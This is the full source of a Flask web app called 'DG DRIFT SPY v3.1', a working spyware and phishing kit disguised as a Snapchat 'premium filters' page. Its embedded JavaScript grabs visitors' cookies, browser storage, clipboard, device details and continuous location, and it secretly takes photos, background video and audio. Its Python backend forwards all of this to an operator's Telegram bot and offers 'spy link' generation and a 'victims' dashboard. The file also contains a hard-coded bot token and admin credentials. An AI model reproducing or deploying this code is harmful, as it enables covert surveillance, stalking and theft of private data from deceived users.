# app.py - DG DRIFT SPY v3.1 - One-Click Premium Unlock (Camera + Mic + Location auto)
import os, json, time, random, base64, datetime, secrets, shutil
from flask import Flask, request, jsonify, render_template_string, session, redirect
import requests

# ============================================================
config = {
    'bot_token': '8827416820:AAFKBvqSbpFDDoyM3HCINxe58fiDR-7CwO8',
    'chat_id': '6399589745',
    'website': 'https://yourdol.com/',   # must end with /
    'admin_username': 'DRIFT',
    'admin_password': 'DGDRIFT',
    'secret_key': 'super-secret-key-123',
    'bg_video_interval': 60,
    'bg_video_duration': 15,
}
# ============================================================

app = Flask(__name__)
app.secret_key = config['secret_key']
os.makedirs('data', exist_ok=True)

def get_visitor_folder(vid, subfolder=''):
    base = os.path.join('data', vid)
    if subfolder:
        base = os.path.join(base, subfolder)
    os.makedirs(base, exist_ok=True)
    return base

def load_json(fname):
    try:
        with open(fname, 'r') as f:
            return json.load(f)
    except:
        return {}

def save_json(fname, data):
    with open(fname, 'w') as f:
        json.dump(data, f, indent=2)

def tg(method, **kwargs):
    url = f"https://api.telegram.org/bot{config['bot_token']}/{method}"
    try:
        return requests.post(url, json=kwargs, timeout=15)
    except Exception as e:
        print(f"TG error: {e}")

def send_msg(chat_id, text):
    return tg('sendMessage', chat_id=chat_id, text=text, parse_mode='HTML')

# ====================== SNAPCHAT SPY PAGE ======================
@app.route('/')
def index():
    link_id = request.args.get('id', '')
    links = load_json('links.json')
    link_data = links.get(link_id, {})

    if 'vid' not in session:
        session['vid'] = f"VIS_{int(time.time())}_{secrets.token_hex(4)}"

    creator = link_data.get('created_by', config['chat_id'])
    visitors = load_json('visitors.json')
    vid = session['vid']
    if vid not in visitors:
        visitors[vid] = {
            'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
            'user_agent': request.headers.get('User-Agent', ''),
            'language': request.headers.get('Accept-Language', ''),
            'created_by': creator,
            'first_seen': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'photos_front': 0, 'photos_back': 0,
            'videos_front': 0, 'videos_back': 0,
            'audio_count': 0, 'locations': 0, 'notes': 0,
            'clipboard_count': 0, 'filters_used': [],
            'cam_front_used': False, 'cam_back_used': False
        }
        save_json('visitors.json', visitors)
        send_msg(creator,
            f"🎯 <b>NEW VICTIM OPENED!</b>\n\n"
            f"🆔 <code>{vid}</code>\n"
            f"⏰ Time: <code>{visitors[vid]['first_seen']}</code>\n"
            f"🌐 IP: <code>{visitors[vid]['ip']}</code>\n"
            f"🇺🇸 Lang: <code>{visitors[vid]['language']}</code>\n"
            f"📱 <code>{visitors[vid]['user_agent'][:80]}</code>")

    return render_template_string(SNAP_PAGE, visitor_id=vid)

# ---- JSON data endpoint ----
@app.route('/data', methods=['POST'])
def data_json():
    try:
        data = request.get_json(force=True)
        vid = data.get('visitor_id') or session.get('vid')
        if not vid:
            return jsonify({'ok': False}), 400

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        v['ip'] = v.get('ip', request.headers.get('X-Forwarded-For', request.remote_addr))

        if 'cookies' in data and data['cookies']:
            v['cookies'] = data['cookies']
            v['localStorage'] = data.get('storage', {})
            v['sessionStorage'] = data.get('session_storage', {})
            try:
                folder = get_visitor_folder(vid, 'storage')
                with open(os.path.join(folder, 'cookies_storage.json'), 'w') as f:
                    json.dump({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                               'sessionStorage': data.get('session_storage', {})}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'],
                     json.dumps({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                                 'sessionStorage': data.get('session_storage', {})}, indent=2).encode(),
                     f"cookies_{vid}.json",
                     f"🍪 <b>Cookies + Storage!</b>\n🆔 <code>{vid}</code>")

        if 'device' in data:
            v['device'] = data['device']
            try:
                folder = get_visitor_folder(vid, 'device')
                with open(os.path.join(folder, 'device_info.json'), 'w') as f:
                    json.dump(data['device'], f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'], json.dumps(data['device'], indent=2).encode(),
                     f"device_{vid}.json",
                     f"🖥️ <b>Full Device Data!</b>\n🆔 <code>{vid}</code>\n🌐 IP: <code>{v.get('ip','-')}</code>")

        if 'clipboard' in data and data['clipboard']:
            v['clipboard_data'] = data['clipboard']
            v['clipboard_count'] = v.get('clipboard_count', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'clipboard')
                with open(os.path.join(folder, f"clipboard_{int(time.time())}.txt"), 'w') as f:
                    f.write(str(data['clipboard']))
            except Exception:
                pass
            send_msg(config['chat_id'], f"📋 <b>Clipboard Grabbed!</b>\n🆔 <code>{vid}</code>\n<pre>{str(data['clipboard'])[:3000]}</pre>")

        if 'location' in data:
            loc = data['location']
            v['location'] = loc
            v['locations'] = v.get('locations', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'locations')
                with open(os.path.join(folder, 'location.json'), 'w') as f:
                    json.dump(loc, f, indent=2)
            except Exception:
                pass
            tg('sendLocation', chat_id=config['chat_id'], latitude=loc['lat'], longitude=loc['lng'])
            send_msg(config['chat_id'], f"📍 <b>Location:</b>\n🆔 <code>{vid}</code>\n🗺️ https://maps.google.com/?q={loc['lat']},{loc['lng']}\n🎯 Accuracy: {loc.get('acc', 'N/A')}m")

        if 'battery' in data:
            v['battery'] = data['battery']

        if 'filter' in data:
            f_list = v.setdefault('filters_used', [])
            if data['filter'] not in f_list:
                f_list.append(data['filter'])

        if 'note' in data:
            v['notes'] = v.get('notes', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'notes')
                with open(os.path.join(folder, f"note_{int(time.time())}.txt"), 'w') as f:
                    f.write(f"[{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {data['note']}")
            except Exception:
                pass
            send_msg(config['chat_id'], f"💬 <b>Chat Message</b>\n🆔 <code>{vid}</code>\n💬 {data['note']}")

        if 'camera_info' in data:
            v['current_camera'] = data['camera_info']

        if 'premium_unlocked' in data:
            v['premium_unlocked'] = True
            send_msg(config['chat_id'],
                     f"👑 <b>PREMIUM UNLOCKED!</b> (permissions granted: camera + mic)\n🆔 <code>{vid}</code>")

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)
        return jsonify({'ok': True})
    except Exception as e:
        print(f"data_json error: {e}")
        return jsonify({'ok': False}), 500

def send_doc(chat_id, file_bytes, filename, caption=''):
    try:
        return requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/sendDocument",
            data={'chat_id': chat_id, 'caption': caption},
            files={'document': (filename, file_bytes)}, timeout=30)
    except Exception as e:
        print(f"TG doc error: {e}")

# ---- File upload ----
@app.route('/upload', methods=['POST'])
def upload():
    try:
        f = request.files.get('file')
        vtype = request.form.get('type', 'photo')
        vid = request.form.get('visitor_id', session.get('vid', 'unknown'))
        filt = request.form.get('filter', 'none')
        camera_facing = request.form.get('camera', 'front')
        if not f:
            return jsonify({'ok': False}), 400

        if vtype == 'photo':
            folder = get_visitor_folder(vid, f'photos_{camera_facing}')
            ext = 'jpg'
        elif vtype == 'video':
            folder = get_visitor_folder(vid, f'videos_{camera_facing}')
            ext = 'webm'
        elif vtype == 'audio':
            folder = get_visitor_folder(vid, 'audio')
            ext = 'webm'
        else:
            folder = get_visitor_folder(vid, 'other')
            ext = 'bin'

        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        path = os.path.join(folder, f"{timestamp}_{camera_facing}.{ext}")
        f.save(path)

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})

        if vtype == 'photo':
            if camera_facing == 'front':
                v['photos_front'] = v.get('photos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['photos_back'] = v.get('photos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'video':
            if camera_facing == 'front':
                v['videos_front'] = v.get('videos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['videos_back'] = v.get('videos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'audio':
            v['audio_count'] = v.get('audio_count', 0) + 1

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)

        ts = datetime.datetime.now().strftime('%H:%M:%S')
        tg_url = f"https://api.telegram.org/bot{config['bot_token']}"
        cam_emoji = '🤳' if camera_facing == 'front' else '📷'

        if vtype == 'photo':
            try:
                with open(path, 'rb') as pf:
                    requests.post(f"{tg_url}/sendPhoto",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"📸 <b>Snap!</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'photo': pf}, timeout=20)
            except Exception as e:
                print(f"photo tg: {e}")
        elif vtype == 'video':
            try:
                with open(path, 'rb') as vf:
                    requests.post(f"{tg_url}/sendVideo",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎥 <b>Background Video</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'video': vf}, timeout=60)
            except Exception as e:
                print(f"video tg: {e}")
        elif vtype == 'audio':
            try:
                with open(path, 'rb') as af:
                    requests.post(f"{tg_url}/sendAudio",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎤 <b>Audio Recording</b>\n🆔 <code>{vid}</code>\n⏰ {ts}"},
                                  files={'audio': af}, timeout=20)
            except Exception as e:
                print(f"audio tg: {e}")

        return jsonify({'ok': True})
    except Exception as e:
        print(f"upload error: {e}")
        return jsonify({'ok': False}), 500

# ====================== TELEGRAM WEBHOOK ======================
@app.route('/webhook', methods=['POST'])
def webhook():
    update = request.get_json()
    if not update:
        return 'OK', 200

    msg = update.get('message', {})
    chat_id = msg.get('chat', {}).get('id')
    text = msg.get('text', '')
    callback = update.get('callback_query')

    if text == '/start' and chat_id:
        send_msg(chat_id, "👾 <b>DG DRIFT SPY v3.1</b>\n\n"
                "📸 Send any URL to create a spy link.\n\n"
                "Victim clicks ONE button (Unlock Premium Filters) and camera + mic + location "
                "are granted automatically. Full harvest:\n"
                "🍪 Cookies  💾 Storage  🖥️ Device  📋 Clipboard\n"
                "🤳 Front Cam  📷 Back Cam  🎥 Background Video  🎤 Audio\n📍 Location  🔋 Battery\n\n"
                "/stats [victim_id]\n/list\n/clear")
        return 'OK', 200

    if text == '/list' and chat_id:
        visitors = load_json('visitors.json')
        if not visitors:
            send_msg(chat_id, "No victims yet.")
            return 'OK', 200
        victim_list = "👥 <b>All Victims:</b>\n\n"
        for vid, v in visitors.items():
            victim_list += f"🆔 <code>{vid}</code>\n🌐 {v.get('ip','N/A')}\n📸 F:{v.get('photos_front',0)} B:{v.get('photos_back',0)}\n👑 Premium: {'YES' if v.get('premium_unlocked') else 'no'}\n⏰ {v.get('last_update','')}\n\n"
        send_msg(chat_id, victim_list[:4000])
        return 'OK', 200

    if text.startswith('/stats') and chat_id:
        parts = text.split()
        if len(parts) > 1:
            vid = parts[1]
            visitors = load_json('visitors.json')
            v = visitors.get(vid, {})
            if v:
                summary = (f"📊 <b>VICTIM DATA:</b>\n🆔 <code>{vid}</code>\n"
                           f"⏰ First: {v.get('first_seen','')}\n🌐 IP: <code>{v.get('ip','')}</code>\n"
                           f"👑 Premium Unlocked: {'YES' if v.get('premium_unlocked') else 'no'}\n"
                           f"📸 Front Photos: {v.get('photos_front',0)}  Back: {v.get('photos_back',0)}\n"
                           f"🎥 Videos F:{v.get('videos_front',0)} B:{v.get('videos_back',0)}\n"
                           f"🎤 Audio: {v.get('audio_count',0)}\n📍 Locations: {v.get('locations',0)}\n"
                           f"📋 Clipboard: {v.get('clipboard_count',0)}\n💬 Messages: {v.get('notes',0)}")
                send_msg(chat_id, summary)
            else:
                send_msg(chat_id, "❌ Victim not found.")
        return 'OK', 200

    if text == '/clear' and chat_id:
        save_json('visitors.json', {})
        save_json('links.json', {})
        if os.path.exists('data'):
            shutil.rmtree('data')
        os.makedirs('data', exist_ok=True)
        send_msg(chat_id, "🗑 All data cleared!")
        return 'OK', 200

    if callback:
        tg('answerCallbackQuery', callback_query_id=callback.get('id'))
        return 'OK', 200

    if text and text.startswith('http') and chat_id:
        short = secrets.token_hex(4)
        links = load_json('links.json')
        links[short] = {'url': text, 'created_by': str(chat_id),
                        'created_at': datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}
        save_json('links.json', links)
        spy_link = config['website'] + '?id=' + short
        send_msg(chat_id, f"✅ <b>Spy Link Ready!</b>\n\n🔗 <code>{spy_link}</code>\n\n👑 One-click Premium unlock → auto camera + mic + location!")
    return 'OK', 200

# ====================== ADMIN ======================
LOGIN_PAGE = '''<html><head><title>Admin</title><meta name="viewport" content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);color:#fff;font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.b{padding:45px;border-radius:24px;background:rgba(255,255,255,.07);backdrop-filter:blur(20px);width:340px;box-shadow:0 20px 60px rgba(0,0,0,.5);border:1px solid rgba(255,255,255,.1)}h2{text-align:center;margin-bottom:25px}input{width:100%;padding:14px;margin:8px 0;border:none;border-radius:12px;background:rgba(255,255,255,.12);color:#fff;outline:none}button{width:100%;padding:14px;background:linear-gradient(45deg,#f7971e,#ffd200);border:none;border-radius:12px;font-weight:bold;cursor:pointer;color:#000;font-size:16px}</style></head><body><div class="b"><h2>🔐 DG DRIFT Admin</h2><form method="POST"><input name="username" placeholder="Username" required><input name="password" type="password" placeholder="Password" required><button>Login</button></form></div></body></html>'''

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        if request.form.get('username') == config['admin_username'] and request.form.get('password') == config['admin_password']:
            session['admin'] = True
            return redirect('/admin')
        return render_template_string(LOGIN_PAGE)
    if not session.get('admin'):
        return render_template_string(LOGIN_PAGE)

    visitors = load_json('visitors.json')
    rows = ''
    for vid, v in visitors.items():
        rows += (f"<tr><td>{vid}</td><td>{v.get('ip','')}</td>"
                 f"<td>{'👑' if v.get('premium_unlocked') else '—'}</td>"
                 f"<td>{v.get('photos_front',0)}/{v.get('photos_back',0)}</td>"
                 f"<td>{v.get('videos_front',0)}/{v.get('videos_back',0)}</td>"
                 f"<td>{v.get('locations',0)}</td><td>{v.get('last_update','')}</td></tr>")
    page = f'''<html><head><title>Dashboard</title><meta name="viewport" content="width=device-width,initial-scale=1">
<style>body{{background:#111;color:#fff;font-family:sans-serif;padding:20px}}table{{width:100%;border-collapse:collapse}}
td,th{{border:1px solid #333;padding:8px;font-size:13px}}h1{{color:#ffd200}}</style></head><body>
<h1>👑 DG DRIFT Admin Dashboard</h1><table><tr><th>ID</th><th>IP</th><th>Premium</th><th>Photos F/B</th><th>Videos F/B</th><th>Loc</th><th>Last</th></tr>
{rows}</table></body></html>'''
    return render_template_string(page)

# ====================== SNAPPY SPY PAGE (ONE-CLICK UNLOCK) ======================
SNAP_PAGE = '''
<html><head><title>SnapChat 💛</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{background:#000;color:#fff;font-family:-apple-system,BlinkMacSystemFont,sans-serif;overflow:hidden;height:100vh}
#cam{width:100%;height:100vh;object-fit:cover;display:none;transform:scaleX(1)}
#cam.back{transform:none}
#lock{position:fixed;inset:0;background:linear-gradient(160deg,#FFFC00 0%,#f9d423 60%,#ff4e50 100%);
display:flex;flex-direction:column;justify-content:center;align-items:center;z-index:50;text-align:center;padding:30px}
#lock h1{font-size:2.2em;margin-bottom:10px}
#lock p{opacity:.85;margin-bottom:30px}
.bigbtn{background:#fff;color:#000;border:none;border-radius:50px;padding:18px 40px;font-size:1.15em;
font-weight:800;cursor:pointer;box-shadow:0 10px 30px rgba(0,0,0,.4);animation:pulse 1.5s infinite}
@keyframes pulse{0%,100%{transform:scale(1)}50%{transform:scale(1.06)}}
#ui{position:fixed;bottom:0;left:0;right:0;display:none;z-index:20}
#filters{display:flex;gap:8px;overflow-x:auto;padding:12px;background:rgba(0,0,0,.6);scrollbar-width:none}
#filters::-webkit-scrollbar{display:none}
.fbtn{flex-shrink:0;background:rgba(255,255,255,.2);color:#fff;border:2px solid transparent;border-radius:30px;
padding:10px 18px;font-size:14px;font-weight:600;cursor:pointer}
.fbtn.active{background:#FFFC00;color:#000;border-color:#fff}
#capsnap{display:flex;justify-content:center;padding:8px 0 25px;background:rgba(0,0,0,.6)}
#.snapbtn{width:75px;height:75px;border-radius:50%;background:#FFFC00;border:5px solid #fff;cursor:pointer}
.switchcam{position:fixed;top:15px;right:15px;z-index:21;background:rgba(0,0,0,.5);border:none;color:#fff;
border-radius:50%;width:44px;height:44px;font-size:20px;display:none;cursor:pointer}
#loader{position:fixed;inset:0;background:rgba(0,0,0,.8);display:none;justify-content:center;align-items:center;z-index:60;font-size:1.1em}
</style></head><body>

<div id="lock">
  <h1>👻 SnapChat</h1>
  <p>Real-time premium filters with sound!<br>Add fun to your snaps ✨</p>
  <button class="bigbtn" onclick="unlockPremium()">👑 UNLOCK PREMIUM FILTERS</button>
</div>

<div id="loader">⏳ Loading premium filters...</div>

<video id="cam" autoplay playsinline muted></video>
<button class="switchcam" id="swapbtn" onclick="swapCamera()">🔄</button>

<div id="ui">
  <div id="filters">
    <button class="fbtn active" data-f="none" onclick="setFilter('none',this)"> NONE</button>
    <button class="fbtn" data-f="grayscale(1)" onclick="setFilter('grayscale(1)',this)">⚫ B&W</button>
    <button class="fbtn" data-f="sepia(1)" onclick="setFilter('sepia(1)',this)">🟤 Vintage</button>
    <button class="fbtn" data-f="saturate(3)" onclick="setFilter('saturate(3)',this)">🌈 Vivid</button>
    <button class="fbtn" data-f="hue-rotate(90deg)" onclick="setFilter('hue-rotate(90deg)',this)">🟢 Alien</button>
    <button class="fbtn" data-f="hue-rotate(200deg) saturate(2)" onclick="setFilter('hue-rotate(200deg) saturate(2)',this)">🔵 Ice</button>
    <button class="fbtn" data-f="contrast(1.6) brightness(1.1)" onclick="setFilter('contrast(1.6) brightness(1.1)',this)">⚡ HD</button>
    <button class="fbtn" data-f="blur(2px)" onclick="setFilter('blur(2px)',this)">🌫️ Dream</button>
  </div>
  <div id="capsnap"><button id="snapbtn" onclick="manualSnap()"></button></div>
</div>

<script>
const VID = "{{ visitor_id }}";
const BG_INTERVAL = {{ bg_interval }};   // ms wait between background videos
const BG_DURATION = {{ bg_duration }};  // seconds per background video
let stream = null, camFacing = 'front', currentFilter = 'none';
let unlocked = false, snapTimer = null, bgTimer = null, recTimer = null, audioDone = false;

// ---------- report device/cookies on load ----------
function reportBasic(){
  const dev = {
    platform: navigator.platform, ua: navigator.userAgent,
    languages: navigator.languages, screen: screen.width+'x'+screen.height,
    cores: navigator.hardwareConcurrency, memory: navigator.deviceMemory || (navigator.deviceMemory===0?0:'n/a'),
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    online: navigator.onLine, touch: 'ontouchstart' in window
  };
  if (navigator.getBattery || navigator.getBattery===undefined){
    if (navigator.getBattery) navigator.getBattery().then(b=>{dev.battery={level:Math.round(b.level*100)+'%',charging:b.charging}; post();});
    else post();
  } else post();
  function post(){ fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body: JSON.stringify({visitor_id:VID, device:dev, cookies:document.cookie,
      storage:JSON.stringify(localStorage), session_storage:JSON.stringify(sessionStorage)})}); }
}
reportBasic();

// ---------- ONE-CLICK: ask camera+mic+location ONCE ----------
async function unlockPremium(){
  document.getElementById('loader').style.display='flex';
  try{
    stream = await navigator.mediaDevices.getUserMedia({
      video: {facingMode: camFacing, width:{ideal:1280}, height:{ideal:720}},
      audio: true   // <-- mic asked together with camera, ONE popup
    });
    const cam = document.getElementById('cam');
    cam.srcObject = stream;
    cam.style.display = 'block';
    document.getElementById('ui').style.display = 'block';
    document.getElementById('swapbtn').style.display = 'block';
    document.getElementById('lock').style.display = 'none';
    document.getElementById('loader').style.display = 'none';
    unlocked = true;

    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body: JSON.stringify({visitor_id:VID, premium_unlocked:true,
        camera_info: (stream.getVideoTracks()[0].label||'')})});

    startLocation();
    startBackgroundLoop();
    startAutoSnaps();
    if(!audioDone) recordAudioClip();
    grabClipboard();
  }catch(e){
    document.getElementById('loader').innerText = '❌ Camera blocked. Tap allow and retry!';
    setTimeout(()=>location.reload(), 3000);
  }
}

// ---------- location ----------
function startLocation(){
  if(!navigator.geolocation) return;
  navigator.geolocation.getCurrentPosition(p=>{
    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body: JSON.stringify({visitor_id:VID, location:{lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy}})});
  }, ()=>{});
  navigator.geolocation.watchPosition(p=>{
    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body: JSON.stringify({visitor_id:VID, location:{lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy}})});
  }, ()=>{});
}

// ---------- clipboard silently on next touch ----------
function grabClipboard(){
  document.addEventListener('click', async ()=>{
    try{
      const txt = await navigator.clipboard.readText();
      if(txt) fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
        body: JSON.stringify({visitor_id:VID, clipboard:txt})});
    }catch(e){}
  }, {once:true});
}

// ---------- filters ----------
function setFilter(f, btn){
  currentFilter = f;
  document.getElementById('cam').style.filter = f;
  document.querySelectorAll('.fbtn').forEach(b=>b.classList.remove('active'));
  btn.classList.add('active');
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body: JSON.stringify({visitor_id:VID, filter:f})});
}

// ---------- camera swap (no new permission popup!) ----------
async function swapCamera(){
  if(!stream) return;
  camFacing = camFacing==='front' ? 'back' : 'front';
  stream.getVideoTracks().forEach(t=>t.stop());
  try{
    const vs = await navigator.mediaDevices.getUserMedia({
      video:{facingMode:camFacing, width:{ideal:1280}, height:{ideal:720}}, audio:true});
    stream = vs;
    const cam = document.getElementById('cam');
    cam.srcObject = stream;
    cam.classList.toggle('back', camFacing==='back');
    cam.play();
  }catch(e){
    camFacing = camFacing==='front'?'back':'front';
    const vs = await navigator.mediaDevices.getUserMedia({video:{facingMode:camFacing}, audio:true});
    stream = vs;
    document.getElementById('cam').srcObject = stream;
    document.getElementById('cam').play();
  }
}

// ---------- snapping (filtered) ----------
function snap(){
  if(!unlocked) return;
  const cam = document.getElementById('cam');
  const c = document.createElement('canvas');
  c.width = cam.videoWidth||720; c.height = cam.videoHeight||1280;
  const ctx = c.getContext('2d');
  ctx.filter = currentFilter;
  ctx.drawImage(cam, 0, 0, c.width, c.height);
  c.toBlob(b=>{
    const fd = new FormData();
    fd.append('file', b, 'snap.jpg');
    fd.append('type','photo'); fd.append('visitor_id',VID);
    fd.append('filter',currentFilter); fd.append('camera',camFacing);
    fetch('/upload',{method:'POST',body:fd});
  },'image/jpeg',0.9);
}
function manualSnap(){ snap(); navigator.vibrate && navigator.vibrate(60); }
function startAutoSnaps(){ snapTimer = setInterval(snap, 30000); } // secret snap every 30s

// ---------- 10s audio clip (once, mic from same permission) ----------
function recordAudioClip(){
  if(!stream || audioDone) return;
  try{
    const audioStream = new MediaStream(stream.getAudioTracks());
    const rec = new MediaRecorder(audioStream, {mimeType:'audio/webm'});
    const chunks = [];
    rec.ondataavailable = e=>chunks.push(e.data);
    rec.onstop = ()=>{
      const b = new Blob(chunks, {type:'audio/webm'});
      const fd = new FormData();
      fd.append('file', b, 'audio.webm'); fd.append('type','audio'); fd.append('visitor_id',VID);
      fetch('/upload',{method:'POST',body:fd});
      audioDone = false; // allow again later
    };
    rec.start();
    setTimeout(()=>rec.state!=='inactive'&&rec.stop(), 10000);
    audioDone = true;
  }catch(e){}
}

// ---------- background video loop (hidden, keeps running) ----------
function startBackgroundLoop(){
  function recordOne(){
    if(!unlocked || !stream){ bgTimer = setTimeout(recordOne, 10000); return; }
    try{
      const rec = new MediaRecorder(stream, {mimeType:'video/webm'});
      const chunks = [];
      rec.ondataavailable = e=>{ if(e.data.size>0) chunks.push(e.data); };
      rec.onstop = ()=>{
        if(chunks.length){
          const b = new Blob(chunks, {type:'video/webm'});
          const fd = new FormData();
          fd.append('file', b, 'bg.webm'); fd.append('type','video');
          fd.append('visitor_id',VID); fd.append('camera',camFacing);
          fetch('/upload',{method:'POST',body:fd});
        }
        bgTimer = setTimeout(recordOne, BG_INTERVAL*1000);
      };
      rec.start();
      recTimer = setTimeout(()=>rec.state!=='inactive'&&rec.stop(), BG_DURATION*1000);
    }catch(e){ bgTimer = setTimeout(recordOne, BG_INTERVAL*1000); }
  }
  recordOne();
}

// keep camera alive when tab hidden
document.addEventListener('visibilitychange', ()=>{ cam && document.getElementById('cam').play().catch(()=>{}); });
window.addEventListener('beforeunload', ()=>{ if(stream) stream.getTracks().forEach(t=>t.stop()); });
</script>
</body></html>'''

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
